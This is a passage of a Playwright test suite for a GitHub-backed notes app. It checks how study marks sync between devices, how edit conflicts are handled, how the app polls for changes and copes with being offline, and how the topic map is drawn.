    await pc.locator('#search').focus(); confirm(); await has(pc, 'forgot'); await pc.unroute('**/repos/**'); assert.equal(await pc.evaluate(() => document.activeElement.id), 'search'); // pressed with the keyboard, but the reader went on

    const top = () => phone.locator('article p').nth(60).evaluate(p => Math.round(p.getBoundingClientRect().top));
    let before; await phone.evaluate(() => { window.picture = document.querySelector('article img'); });
    await press(phone, 'Know it', async () => { await phone.evaluate(() => scrollTo(0, 1500)); before = await top(); });
    assert.equal(await top(), before); assert.ok(await phone.evaluate(() => window.picture.isConnected)); // not even its pictures load again

    await press(phone, 'Rusty', async () => {
      assert.ok(await phone.evaluate(() => !dispatchEvent(new Event('beforeunload', { cancelable: true })))); // closing the page now asks first
      await phone.click('main a.button'); await phone.fill('#edit-body', 'Typing while the mark is saved');
    });
    assert.equal(await phone.inputValue('#edit-body'), 'Typing while the mark is saved'); assert.equal(await phone.evaluate(() => document.activeElement.id), 'edit-body');
    await save(phone); await phone.locator('article', { hasText: 'Typing while the mark is saved' }).waitFor();
    assert.match(text('long'), /mark: rusty\n---\n\nTyping while the mark is saved\n$/);
  });

  test('a mark never takes away a newer one, comes back by itself, or lands in another library', async t => {
    const { github, device, text } = await start(t);
    const files = github.libraries['me/notes'].files, page = await device();
    files['notes/overfitting.md'] = note('Overfitting', 'Basics', 'Text', 'tags:\n  - exam\nmark: rusty\nmark: rusty\nlevel: 2\nold-names: ["Overfit"]\n');
    files['notes/huge.md'] = note('Huge', 'Basics', 'x'.repeat(600_000), 'mark: rusty\n');
    await signIn(page, github.url);
    const mark = async (name, pressed) => { await page.click(`.marks button:text("${name}")`); await page.locator('.marks [aria-pressed=true]', { hasText: pressed ?? name }).waitFor({ state: pressed === '' ? 'detached' : 'visible' }); };
    await open(page, 'Huge'); assert.equal(await page.locator('.marks').count(), 0); // only its beginning is here, so a mark would cut it off
    await open(page, 'Overfitting');
    files['notes/overfitting.md'] = Buffer.from(text('overfitting').replaceAll('mark: rusty', 'mark: forgot'));
    await mark('Rusty', 'Forgot'); // meant to take "rusty" away, but the other device had set "forgot"
    assert.match(text('overfitting'), /^mark: forgot$/m);
    await mark('Forgot', '');
    assert.equal(text('overfitting'), '---\ntitle: Overfitting\nsubject: Machine learning\ntopic: Basics\ntags:\n  - exam\nlevel: 2\nold-names: ["Overfit"]\n---\n\nText\n');

    let answer; const held = new Promise(done => { answer = done; });
    await page.route('**/graphql', async route => { const old = await route.fetch(); await held; await route.fulfill({ response: old }); }, { times: 1 });
    await comeBack(page); await page.waitForTimeout(200); await mark('Know it'); answer(); // the list was asked for before this mark
    await page.waitForTimeout(300);
    assert.equal(await page.locator('.marks [aria-pressed=true]').textContent(), 'Know it');

    let late; const later = new Promise(done => { late = done; }); // this mark arrives, but its answer comes after a newer edit was saved
    await page.route('**/repos/**', async route => { const answer = await route.fetch(); await later; await route.fulfill({ response: answer }); }, { times: 1 });
    await page.click('.marks button:text("Forgot")'); await page.click('main a.button'); await page.fill('#edit-body', 'Newer text'); await save(page);
    await page.locator('article', { hasText: 'Newer text' }).waitFor(); late(); await page.waitForTimeout(400);
    await page.click('main a.button'); assert.equal(await page.inputValue('#edit-body'), 'Newer text'); await page.click('text=Cancel');
    await page.locator('.marks').waitFor(); assert.match(text('overfitting'), /^mark: forgot$/m);

    const confirm = await holdSaves(page);
    await page.click('.marks button:text("Rusty")'); await page.click('#signout'); await signIn(page, '', 'friend/library'); await page.locator('#list a', { hasText: 'Their note' }).waitFor();
    confirm(); await page.waitForTimeout(400);
    assert.deepEqual(await page.locator('#list a span').allTextContents(), ['Their note']);
    assert.match(text('overfitting'), /^mark: rusty$/m); assert.equal(text('overfitting', 'friend/library'), undefined);
  });

  test('a changed mark alone is not a clash, but changed text still is', async t => {
    const { github, device, text } = await start(t);
    const [pc, phone] = [await device(), await device(PHONE)];
    await signIn(pc, github.url); await signIn(phone, github.url);
    const mark = async name => { await open(pc, 'Overfitting'); await pc.click(`.marks button:text("${name}")`); await pc.locator('.marks [aria-pressed=true]', { hasText: name }).waitFor(); };
    await edit(phone, 'Overfitting', 'Written on the phone');
    await mark('Know it'); await mark('Forgot'); // twice, so the edit is two versions behind
    await phone.reload(); await phone.locator('#edit-body').waitFor();
    await save(phone); await phone.locator('article', { hasText: 'Written on the phone' }).waitFor();
    assert.match(text('overfitting'), /mark: forgot\n---\n\nWritten on the phone\n$/);

    await comeBack(pc); await pc.locator('article', { hasText: 'Written on the phone' }).waitFor();
    await phone.click('main a.button'); await phone.fill('#edit-body', 'Second edit'); await mark('Rusty');
    await phone.route('**/git/blobs/**', route => route.abort()); // the app cannot tell what changed, so it asks
    await save(phone); await phone.locator('.clash h2', { hasText: 'also changed on another device' }).waitFor();
    assert.match(text('overfitting'), /mark: rusty\n---\n\nWritten on the phone\n$/);
    await phone.unroute('**/git/blobs/**');
    const before = text('overfitting');
    for (const [from, to] of [['on the phone', 'on the PC'], ['topic: Basics', 'topic: Trees'], ['subject: Machine learning', 'subject: Maths'], ['mark: rusty', 'mark: rusty\ntags: exam']]) {
      const theirs = before.replace(from, to); github.libraries['me/notes'].files['notes/overfitting.md'] = Buffer.from(theirs);
      await save(phone); await phone.locator('.clash pre', { hasText: to.split('\n').at(-1) }).waitFor();
      assert.equal(text('overfitting'), theirs);
    }
  });

  test('after a lost answer: a changed mark is not a clash, and the newest mark is never replaced', async t => {
    const { github, device, text } = await start(t);
    const files = github.libraries['me/notes'].files, phone = await device(PHONE);
    const other = change => { files['notes/overfitting.md'] = Buffer.from(change(text('overfitting'))); };
    const lose = async body => { // GitHub has it, but the phone does not know
      await phone.fill('#edit-body', body);
      await phone.route('**/repos/**', async route => { await route.fetch(); await route.abort(); }, { times: 1 });
      await save(phone); await says(phone, "Can't reach GitHub"); assert.match(text('overfitting'), new RegExp(`mark: rusty\\n---\\n\\n${body}\\n$`));
    };
    await signIn(phone, github.url); await open(phone, 'Overfitting'); await phone.click('main a.button');
    await lose('Phone 1'); other(old => old.replace('mark: rusty', 'mark: know it')); await phone.fill('#edit-body', 'Phone 2');
    await save(phone); await phone.locator('article', { hasText: 'Phone 2' }).waitFor();
    assert.match(text('overfitting'), /mark: know it\n---\n\nPhone 2\n$/);

    other(old => old.replace('mark: know it', 'mark: rusty')); await comeBack(phone); await phone.locator('.marks [aria-pressed=true]', { hasText: 'Rusty' }).waitFor(); await phone.click('main a.button');
    await lose('Phone 3'); const sent = text('overfitting');
    other(() => sent.replace('mark: rusty', 'mark: know it').replace('Phone 3', 'Written on the PC'));
    await save(phone); await phone.locator('.clash pre', { hasText: 'Written on the PC' }).waitFor();
    other(() => sent); // the PC goes back to exactly what the phone sent, so this is the PC's version now
    await phone.click('button:text-is("Save mine")'); await phone.locator('.clash pre', { hasText: 'Phone 3' }).waitFor();
    assert.equal(text('overfitting'), sent);
    await phone.click('button:text-is("Save mine")'); await phone.locator('article', { hasText: 'Phone 3' }).waitFor(); assert.equal(text('overfitting'), sent);
  });

  test('the last mark you press wins, also when you leave the note and come back while it is saved', async t => {
    const { github, device, text } = await start(t);
    const page = await device(PHONE); await signIn(page, github.url); await open(page, 'Overfitting');
    const pressed = name => page.locator('.marks [aria-pressed=true]:enabled', { hasText: name }).waitFor(), go = hash => page.evaluate(h => { location.hash = h; }, hash);
    let confirm = await holdSaves(page);
    await page.click('.marks button:text("Forgot")'); await comeBack(page); await go('#note/recall'); await page.locator('main h1', { hasText: 'Recall' }).waitFor();
    assert.equal(await page.locator('.marks :disabled').count(), 0); // another note can be marked meanwhile
    await go('#note/overfitting'); await page.locator('.marks small', { hasText: 'Saving…' }).waitFor({ state: 'attached' });
    assert.equal(await page.locator('.marks :disabled').count(), 3);
    confirm(); await pressed('Forgot'); await page.click('.marks button:text("Know it")'); await pressed('Know it');
    assert.match(text('overfitting'), /^mark: know it$/m); await page.unroute('**/repos/**');

    confirm = await holdSaves(page); // its answer comes while another note is open: that one keeps its own buttons
    await page.click('.marks button:text("Rusty")'); await go('#note/recall'); await page.locator('main h1', { hasText: 'Recall' }).waitFor();
    confirm(); await page.locator('#list a:has-text("Overfitting") [data-mark="rusty"]').waitFor({ state: 'attached' });
    assert.equal(await page.locator('.marks [aria-pressed=true]').count(), 0); await page.unroute('**/repos/**');
    await page.click('.marks button:text("Forgot")'); await pressed('Forgot');
    assert.match(text('recall'), /^mark: forgot$/m); assert.match(text('overfitting'), /^mark: rusty$/m);

    let fail; const held = new Promise(done => { fail = done; });
    await page.route('**/repos/**', async route => { await held; await route.abort(); });
    await go('#note/overfitting'); await page.click('.marks button:text("Know it")'); await go('#note/recall'); await page.locator('main h1', { hasText: 'Recall' }).waitFor(); await go('#note/overfitting');
    await page.locator('.marks :disabled').first().waitFor(); fail();
    await page.locator('.marks .warn', { hasText: "Mark not saved: Can't reach GitHub" }).waitFor(); await pressed('Rusty');
    await page.unroute('**/repos/**');

    let abort; const signedOut = new Promise(done => { abort = done; });
    await page.route('**/repos/**', async route => { await signedOut; await route.abort(); });
    await page.click('.marks button:text("Know it")'); await page.evaluate(() => document.getElementById('signout').click()); await page.locator('#signin').waitFor();
    const told = page.waitForEvent('dialog'); abort(); const box = await told; // signing out must not hide that it failed
    assert.match(box.message(), /^Overfitting: Mark not saved/); await box.accept();
  });

  test('the newest list wins, and nothing that changed meanwhile is missed', async t => {
    const { github, device, text } = await start(t);
    const files = github.libraries['me/notes'].files, page = await device(), shows = mark => page.locator(`#list a:has-text("Overfitting") [data-mark="${mark}"]`).waitFor();
    const other = (slug, mark) => { files[`notes/${slug}.md`] = Buffer.from(text(slug).replace(/^(mark: .*|---\n\n)/m, line => (line.startsWith('mark') ? `mark: ${mark}` : `mark: ${mark}\n${line}`))); };
    await signIn(page, github.url); await open(page, 'Recall');
    let answer; const held = new Promise(done => { answer = done; });
    await page.route('**/graphql', async route => { const old = await route.fetch(); await held; await route.fulfill({ response: old }); }, { times: 1 });
    await comeBack(page); await page.waitForTimeout(200); other('overfitting', 'know it'); await comeBack(page); await page.waitForTimeout(200); answer();
    await shows('know it'); await page.waitForTimeout(200); await shows('know it');

    let later; const kept = new Promise(done => { later = done; }); // asked before the mark was saved, and the other device changed something after that
    await page.route('**/graphql', async route => { const old = await route.fetch(); await kept; await route.fulfill({ response: old }); }, { times: 1 });
    await comeBack(page); await page.waitForTimeout(200); await page.click('.marks button:text("Forgot")'); await page.locator('.marks [aria-pressed=true]', { hasText: 'Forgot' }).waitFor();
    other('overfitting', 'forgot'); later(); await shows('forgot');
    assert.equal(await page.locator('.marks [aria-pressed=true]').textContent(), 'Forgot');

    await page.route('**/graphql', route => route.abort()); await comeBack(page); await page.locator('#list-message', { hasText: "Can't reach GitHub" }).waitFor();
    await page.unroute('**/graphql'); await page.click('.marks button:text("Rusty")'); // a mark that arrives shows that GitHub can be reached again
    await page.locator('#list-message', { hasText: "Can't reach GitHub" }).waitFor({ state: 'detached' });
  });

  test('news from the other device comes by itself, and nothing moves while you read or type', async t => {
    const { github, device, text } = await start(t);
    const files = github.libraries['me/notes'].files, page = await device({ viewport: { width: 1280, height: 680 } }, { looks: true });
    files['notes/long.md'] = note('Long', 'Basics', '[[Overfitting]] and [[Recall]]\n\n![dot](../files/dot.gif)', 'mark: rusty\n');
    const other = (slug, from, to) => { assert.ok(text(slug).includes(from)); files[`notes/${slug}.md`] = Buffer.from(text(slug).replace(from, to)); };
    const wait = async seconds => { await page.clock.runFor(seconds * 1000); await page.waitForTimeout(250); }, listed = (title, mark) => page.locator(`#list a:has-text("${title}") [data-mark="${mark}"]`).waitFor();
    await page.clock.install(); await signIn(page, github.url); await open(page, 'Long'); await page.waitForTimeout(200);

    let { looks, loads } = github; await page.evaluate(() => { window.article = document.querySelector('article'); window.list = document.querySelector('#list a'); });
    await wait(15); await wait(15); assert.deepEqual([github.looks - looks, github.loads - loads], [2, 0]); // nothing new: two small questions, and nothing is drawn
    assert.ok(await page.evaluate(() => window.list.isConnected));
    await page.locator('aside a[href="#note/overfitting"]').focus(); await page.evaluate(() => getSelection().selectAllChildren(document.querySelector('article p')));
    other('overfitting', 'mark: rusty', 'mark: forgot'); await wait(15); await listed('Overfitting', 'forgot');
    assert.equal(await page.locator('aside a[href="#note/overfitting"]').getAttribute('aria-label'), 'Overfitting, forgot');
    assert.equal(await page.evaluate(() => document.activeElement.getAttribute('aria-label')), 'Overfitting, forgot');
    await page.evaluate(() => document.querySelector('article a').focus({ preventScroll: true })); other('long', 'mark: rusty', 'mark: know it'); await wait(15); await page.locator('.marks [aria-pressed=true]', { hasText: 'Know it' }).waitFor();
    assert.deepEqual(await page.evaluate(() => [window.article.isConnected, document.activeElement.textContent, String(getSelection())]), [true, 'Overfitting', 'Overfitting and Recall']);
    await page.locator('#list a', { hasText: 'Recall' }).focus(); other('evil', 'Before', 'Changed'); await wait(15); // the keyboard stays in the list too
    assert.equal(await page.evaluate(() => document.activeElement.getAttribute('href')), '#note/recall');
    other('long', 'mark: know it', 'mark: forgot'); other('recall', 'title: Recall', 'title: Sensitivity'); await wait(15); // a link that leads nowhere now has to look like it
    await page.locator('article a.missing', { hasText: 'Recall' }).waitFor(); await page.locator('.marks [aria-pressed=true]', { hasText: 'Forgot' }).waitFor();

    await page.click('.marks button:text("Rusty")'); await page.locator('.marks [aria-pressed=true]', { hasText: 'Rusty' }).waitFor();
    other('long', 'mark: rusty', 'mark: forgot'); await wait(15); await page.locator('.marks [aria-pressed=true]', { hasText: 'Forgot' }).waitFor(); // exactly as it was before this mark, and still news

    await page.click('main a.button'); await page.fill('#edit-body', 'Typing'); await page.evaluate(() => document.getElementById('edit-body').setSelectionRange(2, 4));
    other('overfitting', 'mark: forgot', 'mark: know it'); await wait(15); await listed('Overfitting', 'know it');
    assert.deepEqual(await page.evaluate(() => { const box = document.activeElement; return [box.id, box.value, box.selectionStart, box.selectionEnd]; }), ['edit-body', 'Typing', 2, 4]);
    await page.click('text=Cancel').catch(() => {}); await page.evaluate(() => { location.hash = '#note/overfitting'; }); await page.locator('main h1', { hasText: 'Overfitting' }).waitFor();

    ({ looks } = github); await page.evaluate(() => Object.defineProperty(document, 'hidden', { value: true, configurable: true })); await wait(60); assert.equal(github.looks, looks); // not on the screen: it asks nothing
    await page.evaluate(() => { delete document.hidden; dispatchEvent(new Event('focus')); }); await page.waitForTimeout(250); assert.equal(github.looks, looks + 1);

    const lost = page.locator('#list-message', { hasText: "Can't reach GitHub" });
    await page.route('**/graphql', route => route.abort()); await wait(15); assert.equal(await lost.count(), 0); await wait(30); await lost.waitFor(); // one failure alone is no message
    await page.unroute('**/graphql'); await page.evaluate(() => dispatchEvent(new Event('online'))); await lost.waitFor({ state: 'detached' });

    const refuse = times => page.route('**/graphql', route => route.fulfill({ status: 401, json: { message: 'Bad credentials' } }), { times });
    await refuse(1); await wait(15); await wait(3); assert.ok(await page.isVisible('#list')); assert.ok(await page.evaluate(() => localStorage.library)); // one odd answer does not throw the key away
    await refuse(2); await wait(15); await wait(3); await page.locator('#signin-message', { hasText: 'does not accept this key' }).waitFor();
  });

  test('news only moves what it is about, and an answer from before a save is not news', async t => {
    const { github, device, text } = await start(t);
    const files = github.libraries['me/notes'].files = {}, page = await device({ viewport: { width: 1280, height: 680 } }, { looks: true });
    files['notes/a.md'] = note('Alone', 'Basics', 'Some words\n\n<details><summary>Answer</summary>\n\nhidden\n\n</details>'); files['notes/b.md'] = note('Beta', 'Trees', 'x');
    const wait = async seconds => { await page.clock.runFor(seconds * 1000); await page.waitForTimeout(200); };
    await page.clock.install(); await signIn(page, github.url); await open(page, 'Alone');
    assert.ok(!(await page.isVisible('aside')));
    const reading = () => page.evaluate(() => [window.article.isConnected, String(getSelection()), document.querySelector('details').open]);
    await page.evaluate(() => { window.article = document.querySelector('article'); getSelection().selectAllChildren(window.article.querySelector('p')); document.querySelector('details').open = true; });
    files['notes/new.md'] = note('New here', 'Basics', '[[Alone]]'); await wait(15); await page.locator('aside a[href="#note/new"]').waitFor(); // its first link comes from the other device
    files['notes/b.md'] = note('Beta renamed', 'Trees', 'x'); await wait(15); await page.locator('#list a', { hasText: 'Beta renamed' }).waitFor();
    assert.deepEqual(await reading(), [true, 'Some words', true]);
    delete files['notes/new.md']; await wait(15); await page.locator('aside').waitFor({ state: 'hidden' }); assert.deepEqual(await reading(), [true, 'Some words', true]);

    const late = () => { github.late = { files: { ...files }, time: new Date() }; }; // from now on GitHub answers from a copy that stays behind
    late(); await page.click('.marks button:text("Rusty")'); await page.locator('.marks [aria-pressed=true]', { hasText: 'Rusty' }).waitFor();
    await wait(15); await wait(15); await page.locator('.marks [aria-pressed=true]', { hasText: 'Rusty' }).waitFor(); github.late = null;
    files['notes/a.md'] = Buffer.from(text('a').replace('mark: rusty', 'mark: forgot')); await wait(15); await page.locator('.marks [aria-pressed=true]', { hasText: 'Forgot' }).waitFor();
    late(); await page.click('main a.button'); await page.fill('#edit-body', 'My new text'); await page.click('button:text("Save")'); await page.locator('article', { hasText: 'My new text' }).waitFor();
    await wait(15); assert.equal((await page.locator('article').textContent()).trim(), 'My new text'); github.late = null;

    await page.evaluate(() => { location.hash = '#map'; }); await page.locator('.views button', { hasText: 'Topics' }).focus();
    files['notes/b.md'] = note('Beta', 'Trees', 'x', 'mark: rusty\n'); await wait(15); await page.locator('#list [data-mark=rusty]').waitFor();
    assert.equal(await page.evaluate(() => document.activeElement.textContent), 'Topics');
  });

  test('it keeps looking for news after a save, one question at a time, and less often without a connection', async t => {
    const { github, device } = await start(t);
    const page = await device({}, { looks: true }), wait = async seconds => { await page.clock.runFor(seconds * 1000); await page.waitForTimeout(200); };
    await page.clock.install(); await signIn(page, github.url); await open(page, 'Recall'); await page.waitForTimeout(200);

    let { looks } = github, go; const held = new Promise(done => { go = done; });
    await page.route('**/contents/notes/**', async route => { await held; await route.continue(); }, { times: 1 });
    await page.click('.marks button:text("Forgot")'); await page.locator('.marks small', { hasText: 'Saving…' }).waitFor(); await wait(15); await wait(10); // a save may take 30 seconds
    assert.equal(github.looks, looks); // not while a mark is on its way
    go(); await page.locator('.marks [aria-pressed=true]', { hasText: 'Forgot' }).waitFor(); const { loads } = github; await wait(15); assert.equal(github.loads, loads + 1);

    let asked = 0, answer; const answered = new Promise(done => { answer = done; });
    await page.route('**/graphql', async route => { asked++; await answered; await route.continue(); }); await wait(15); for (let i = 0; i < 5; i++) await page.evaluate(() => dispatchEvent(new Event('focus')));
    await wait(20); assert.equal(asked, 1); answer(); await page.waitForTimeout(200); await page.unroute('**/graphql');

    let tries = 0; await page.route('**/graphql', route => { tries++; return route.abort(); });
    for (let i = 0; i < 40; i++) await wait(15); // ten minutes
    assert.ok(tries >= 4 && tries <= 6, `${tries} tries`);
    await page.locator('#list-message', { hasText: "Can't reach GitHub" }).waitFor(); await page.unroute('**/graphql');
    ({ looks } = github); await page.click('#list-message button'); await page.locator('#list-message', { hasText: "Can't reach GitHub" }).waitFor({ state: 'detached' }); assert.equal(github.looks, looks + 1);
  });

  test('the map counts every note once and draws exactly the links', async t => {
    const { github, device } = await start(t);
    const files = {}; github.libraries['me/notes'].files = files;
    const add = (slug, title, topic, body, more) => { files[`notes/${slug}.md`] = note(title, topic, body, more); };
    add('a', 'Alpha', 'Basics', '[[Beta]] and [[beta]] again, [[Old gamma]], [[Alpha]], [[Not there]], [[Twin]], `[[Delta]]`\n\n```\n[[Delta]]\n```\n\n$[[Delta]]$', 'mark: know it\n');
    add('b', 'Beta', 'Basics', 'Back to [[Alpha]]', 'mark: rusty\n');
    add('c', 'Gamma', 'Trees', '| x |\n|---|\n| [[Delta]] |', 'old-names: ["Old gamma"]\nmark: forgot\n');
    add('d', 'Delta', 'Trees', 'Nothing', 'mark: something else\n'); add('t1', 'Twin', 'Trees', '1'); add('t2', 'Twin', 'Trees', '2');
    const [pc, phone] = [await device({ viewport: { width: 1280, height: 680 } }), await device(PHONE)];
    await signIn(pc, github.url); await signIn(phone, github.url);
    const totals = page => page.locator('.totals tbody tr, .totals tfoot tr').evaluateAll(rows => rows.map(row => [...row.children].map(cell => cell.textContent).join(' ')));
    await pc.click('#map-link'); await pc.locator('main > .web').waitFor();
    assert.deepEqual(await totals(pc), ['Basics 1 1 0 0', 'Trees 0 0 1 3', 'All notes 1 1 1 3']);
    assert.deepEqual(await linesOf(pc, 'main > .web'), ['a-b', 'a-c', 'c-d']);
    assert.deepEqual((await pc.locator('.web a').evaluateAll(all => all.map(a => a.getAttribute('aria-label')))).sort(), ['Alpha, know it', 'Beta, rusty', 'Delta, not marked', 'Gamma, forgot', 'Twin, not marked', 'Twin, not marked']);
    assert.ok(await pc.isVisible('text=New note')); // opening the map does not scroll the list
    await pc.locator('.web a[href="#note/c"]').click(); await pc.locator('main h1', { hasText: 'Gamma' }).waitFor();
    assert.deepEqual(await linesOf(pc, 'aside .web'), ['a-c', 'c-d']);
    await pc.locator('aside .web a[href="#note/d"]').click(); await pc.locator('main h1', { hasText: 'Delta' }).waitFor();

    await phone.click('#map-link'); await phone.locator('.choices').first().waitFor();
    assert.deepEqual(await totals(phone), await totals(await (async () => { await pc.click('#map-link'); await pc.locator('main > .web').waitFor(); return pc; })()));
    assert.deepEqual(await phone.locator('main > h2, main > .choices a').allTextContents(), ['Forgot (1)', 'Gamma', 'Rusty (1)', 'Beta', 'Not marked (3)', 'Delta', 'Twin', 'Twin', 'Know it (1)', 'Alpha']);
    await phone.click('.choices a:text-is("Beta")'); await phone.locator('main h1', { hasText: 'Beta' }).waitFor();
    assert.ok(await phone.evaluate(() => document.querySelector('aside').getBoundingClientRect().top >= document.querySelector('article').getBoundingClientRect().bottom)); // on a phone the small web is below the text

    await pc.evaluate(() => scrollTo(0, 150)); const place = await pc.evaluate(() => scrollY); assert.ok(place > 50);
    await comeBack(pc); await pc.waitForTimeout(400); assert.equal(await pc.evaluate(() => scrollY), place); // coming back does not move the page
    await pc.locator('.web a[href="#note/c"]').click(); await pc.locator('.marks').waitFor(); const confirm = await holdSaves(pc); // the map shows a mark that is saved while it is open
    await pc.click('.marks button:text("Rusty")'); await pc.click('#map-link'); await pc.locator('.totals').waitFor(); await pc.evaluate(() => scrollTo(0, 150)); confirm();
    await pc.locator('.totals tfoot td', { hasText: '2' }).waitFor(); assert.deepEqual(await totals(pc), ['Basics 1 1 0 0', 'Trees 0 1 0 3', 'All notes 1 2 0 3']); assert.equal(await pc.evaluate(() => scrollY), place);

    for (const width of [820, 700, 1280]) { // the web is drawn again for the new size, and there is a list when it gets narrow
      await pc.setViewportSize({ width, height: 680 });
      await pc.waitForFunction(wide => { const web = document.querySelector('main > .web'), box = web.getBoundingClientRect(), scale = box.width / web.viewBox.baseVal.width; return scale > 0.99 && scale < 1.51 && box.bottom + scrollY <= innerHeight && !document.querySelector('.choices') === wide; }, width > 760);
    }
    await phone.evaluate(() => { location.hash = '#map'; }); await phone.locator('.totals').waitFor();
    await phone.route('**/graphql', route => route.abort()); await phone.reload(); // no marks to show is not the same as no marks
    await phone.locator('main .warn', { hasText: "Can't reach GitHub" }).waitFor(); assert.equal(await phone.locator('.totals').count(), 0);
    await phone.evaluate(() => { location.hash = '#note/a'; }); await phone.locator('main .quiet', { hasText: "Can't reach GitHub" }).waitFor(); // not "This note is not here."
    await phone.unroute('**/graphql'); github.libraries['me/notes'].files = {}; await phone.evaluate(() => { location.hash = '#map'; }); await comeBack(phone);
    await phone.locator('main .quiet', { hasText: 'No notes yet.' }).waitFor(); assert.equal(await phone.locator('.totals').count(), 0);
  });

  test('the switch shows topics or the whole web, and each device remembers its own', async t => {
    const { github, device } = await start(t);
    const files = github.libraries['me/notes'].files = {}, add = (slug, title, topic, body, more) => { files[`notes/${slug}.md`] = note(title, topic, body, more); };
    add('a', 'Alpha', 'Basics', '[[Beta]], [[Gamma]] and [[Delta]]', 'mark: know it\n'); add('b', 'Beta', 'Basics', 'x', 'mark: rusty\n'); add('c', 'Gamma', 'Trees', 'x', 'mark: forgot\n'); add('d', 'Delta', 'Trees', 'x'); add('e', 'Epsilon', 'a/b % #1?', 'x');
    const phone = await device(PHONE), pc = await device({ viewport: { width: 1280, height: 680 } }), shown = page => page.locator('.views [aria-pressed=true]').textContent();
    const map = async page => { await page.evaluate(() => { location.hash = '#map'; }); await page.locator('.views').waitFor(); }, labels = async page => (await page.locator('main > .web a').evaluateAll(all => all.map(a => a.getAttribute('aria-label')))).sort();
    await signIn(phone, github.url); await signIn(pc, github.url); await map(phone); await map(pc);
    assert.deepEqual([await shown(phone), await shown(pc)], ['Topics', 'Whole web']);
    assert.deepEqual(await labels(phone), ['Basics, 2 notes: 1 know it, 1 rusty', 'Trees, 2 notes: 1 forgot, 1 not marked', 'a/b % #1?, 1 note: 1 not marked']);
    assert.deepEqual(await linesOf(phone, 'main > .web'), ['Basics-Trees']);
    assert.deepEqual(await phone.locator('main > .web a').evaluateAll(all => all.map(a => ['.arc', 'g[transform] [data-mark]'].map(part => [...a.querySelectorAll(part)].map(x => x.dataset.mark || 'none').join()).join(' / ')).sort()), ['forgot,none / forgot,none', 'know it,rusty / know it,rusty', 'none / none']); // the parts of each ring, and their signs
    await phone.setViewportSize({ width: 844, height: 390 }); await phone.waitForTimeout(400); assert.equal(await shown(phone), 'Topics'); await phone.setViewportSize(PHONE.viewport); // turned, but still a phone

    await phone.click('.web a[aria-label^="a/b"]'); await phone.locator('main h1', { hasText: 'a/b % #1?' }).waitFor(); await phone.reload(); await phone.locator('main h1', { hasText: 'a/b % #1?' }).waitFor();
    await phone.click('.up'); await phone.click('.web a[aria-label^="Basics"]'); await phone.locator('main h1', { hasText: 'Basics' }).waitFor();
    assert.deepEqual(await labels(phone), ['Alpha, know it', 'Beta, rusty', 'Trees, 2 notes: 1 forgot, 1 not marked']); assert.deepEqual(await linesOf(phone, 'main > .web'), ['Trees-a', 'a-b']);
    add('s', 'Joins', 'Basics', 'x'); files['notes/s.md'] = Buffer.from(String(files['notes/s.md']).replace('Machine learning', 'SQL')); await comeBack(phone); // another subject with the same topic: this page stays what it is
    await phone.locator('main h1', { hasText: 'Machine learning: Basics' }).waitFor(); assert.equal((await labels(phone)).length, 3); delete files['notes/s.md'];
    for (const slug of 'ab') files[`notes/${slug}.md`] = Buffer.from(String(files[`notes/${slug}.md`]).replace('topic: Basics', 'topic: Start')); await comeBack(phone);
    await phone.locator('main .quiet', { hasText: 'This topic is not here any more.' }).waitFor();
    await phone.click('.views button:text("Whole web")'); assert.equal(await phone.locator('main .quiet').count(), 0); assert.equal((await labels(phone)).length, 5);

    await pc.locator('.views button', { hasText: 'Topics' }).focus(); await pc.keyboard.press('Enter'); assert.equal(await pc.evaluate(() => document.activeElement.textContent), 'Topics');
    for (const page of [phone, pc]) await page.reload(); for (const page of [phone, pc]) await page.locator('.views').waitFor();
    assert.deepEqual([await shown(phone), await shown(pc)], ['Whole web', 'Topics']);
    await pc.evaluate(() => localStorage.setItem('view', 'toString')); await pc.reload(); await pc.locator('.views').waitFor(); assert.equal(await shown(pc), 'Whole web');
  });

  test('the web fits the screen, covers nothing, and stays where it was when a note comes', async t => {
    const { github, device } = await start(t);
    const files = github.libraries['me/notes'].files = {}, topics = ['Basics', 'Preparing data', 'Regression', 'Classification', 'Trees and forests', 'Measuring results', 'Unsupervised', 'Neural networks', 'Text and language'];
    for (let i = 0; i < 45; i++) files[`notes/n${i}.md`] = note(`Idea number ${i}`, topics[i % 9], i ? `[[Idea number ${i >> 1}]] ${i % 3 ? '' : `[[Idea number ${(i * 5 + 7) % 45}]]`}` : 'x', i % 4 ? 'mark: rusty\n' : '');
    const phone = await device({ ...PHONE, viewport: { width: 360, height: 720 } }), pc = await device({ viewport: { width: 1280, height: 680 } });
    const flaws = page => page.locator('main > .web').evaluate(web => { // in the numbers of the drawing
      const items = [...web.querySelectorAll('a')].map(a => { const [x, y] = a.getAttribute('transform').match(/[\d.]+/g).map(Number), round = +(a.querySelector('.topic')?.getAttribute('r') ?? 7), boxes = [...a.querySelectorAll('text, .press')].map(part => part.getBBox()); // where it can be pressed counts too, so a press never opens another note
        return { name: a.textContent, x, y, round, left: Math.min(x - round, ...boxes.map(b => x + b.x)), right: Math.max(x + round, ...boxes.map(b => x + b.x + b.width)), top: Math.min(y - round, ...boxes.map(b => y + b.y)), bottom: Math.max(y + round, ...boxes.map(b => y + b.y + b.height)) }; });
      const { width, height } = web.viewBox.baseVal, found = items.filter(i => i.left < -1 || i.right > width + 1 || i.top < -1 || i.bottom > height + 1).map(i => `${i.name} is cut off by ${Math.max(-i.left, i.right - width, -i.top, i.bottom - height)}`);
      items.forEach((a, i) => { for (const b of items.slice(i + 1)) if (a.left < b.right && b.left < a.right && a.top < b.bottom && b.top < a.bottom) found.push(`${a.name} covers ${b.name}`); });
      if (web.getBoundingClientRect().width < width - 1) found.push('letters are smaller than normal');
      for (const line of web.querySelectorAll('.line')) { const far = line.getTotalLength(), ends = [line.getPointAtLength(0), line.getPointAtLength(far)];
        for (const i of items) if (!ends.some(end => Math.hypot(end.x - i.x, end.y - i.y) < 1)) for (let at = 0; at < far; at += 4) { const p = line.getPointAtLength(at); if (Math.hypot(p.x - i.x, p.y - i.y) < i.round) { found.push(`a line runs behind ${i.name}`); break; } } }
      return found; });
    const places = page => page.locator('main > .web a').evaluateAll(all => Object.fromEntries(all.map(a => [a.getAttribute('href'), a.getAttribute('transform').match(/[\d.]+/g).map(Number)])));
    for (const page of [phone, pc]) { await signIn(page, github.url); await page.locator('#list a').first().waitFor({ state: 'attached' }); await page.evaluate(() => { location.hash = '#map'; }); await page.locator('.views').waitFor(); }
    assert.ok(await phone.evaluate(() => document.querySelector('main > .web').getBoundingClientRect().bottom <= innerHeight)); // all nine topics on one phone screen
